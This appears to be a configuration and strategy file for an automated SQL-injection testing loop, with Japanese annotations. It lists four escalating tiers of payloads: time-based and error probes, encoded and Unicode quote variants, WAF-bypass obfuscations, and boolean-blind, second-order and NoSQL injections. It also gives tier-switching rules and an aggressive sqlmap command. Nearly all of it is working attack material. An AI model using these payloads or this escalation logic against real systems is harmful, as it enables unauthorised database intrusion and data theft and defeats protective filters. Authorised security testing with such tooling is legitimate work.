---
type: sqli
max_iterations: 4
---

# SQLi Refinement Strategy

## Tier 1: Canonical Timing / Error

```
# Timing (DB-agnostic sleep)
' AND SLEEP(5)--
' AND pg_sleep(5)--
'; WAITFOR DELAY '0:0:5'--
' AND 1=(SELECT sleep(5))--

# Error (single quote)
'
"
`
```

**成功条件**: oracle signal-a (time_based) or signal-b (error_based) confirmed。
**次 tier トリガー**: timing delta < 500ms AND no DB error signature。

## Tier 2: Encoding / Quote Variation

```
# URL encoding
%27%20AND%20SLEEP(5)--

# Unicode quote
%e2%80%98 AND SLEEP(5)--

# Backtick / alternative
` AND SLEEP(5)--
\" AND SLEEP(5)--

# Comment variants
/**/AND/**/SLEEP(5)
-- + %0a + newline
```

**成功条件**: encoded variant で timing delta 検出。
**次 tier トリガー**: 全 encoding で failed OR status 403 (WAF)。

## Tier 3: WAF Bypass / Inline Obfuscation

```
# Case randomization
' aNd sLeEp(5)--

# Whitespace variants
'/**/AND/**/SLEEP(5)--
'%09AND%09SLEEP(5)--
'%0dAND%0dSLEEP(5)--

# Keyword split
' /*!AND*/ SLEEP(5)--  (MySQL-specific)
' /*!50000AND*/ SLEEP(5)--

# Alternative syntax
' OR IF(1=1,SLEEP(5),0)--
' AND IF(1=1,(SELECT+1+FROM+(SELECT(SLEEP(5)))a),0)--

# Stacked queries (if allowed)
'; SELECT pg_sleep(5);--
```

**成功条件**: WAF bypass で oracle confirmed。
**次 tier トリガー**: 5 variants で no timing diff。

## Tier 4: Boolean-blind / Second-order / NoSQL

```
# Boolean blind (response diff)
' AND 1=1--   vs   ' AND 1=0--
' AND 'a'='a  vs   ' AND 'a'='b

# Second-order (insert payload via one endpoint, trigger via another)
- /register with username=admin' OR 1=1--
- /login (triggers SELECT with tampered username)

# NoSQL (if backend is MongoDB-like)
{"$ne": null}
{"$regex": ".*"}
{"$where": "sleep(5000)||1"}

# ORM leak (filter[field][startsWith]=a for boolean extraction)
?filter[password][startsWith]=a
```

**成功条件**: oracle signal-c (boolean_based) confirmed OR NoSQL 特有のレスポンス。
**尽きたら**: refuted_with_all_tiers → defense analysis へ。

## Tier Priority Rules

- 前回 oracle が **waf_blocks_payload (r1)** → Tier 3 へ (Tier 2 スキップ可)
- **no_timing_diff (r2)** → Tier 4 (boolean / NoSQL) へ
- **graceful_error_handling (r3)** → Tier 4 (別 technique)
- **second_order_required (i1)** → Tier 4
- **encoding_needed (i2)** → Tier 2
- **unusual_quote_char (i3)** → Tier 2 の quote variants

## SQLMap との統合

Tier 3 以降で SQLMap 自動化も並行実行を推奨:
```bash
sqlmap -u "https://target/search?q=test" \
  --technique=BT \
  --level=5 --risk=3 \
  --batch
```
SQLMap の結果 (hit vs no-hit) を oracle の evidence として追加。
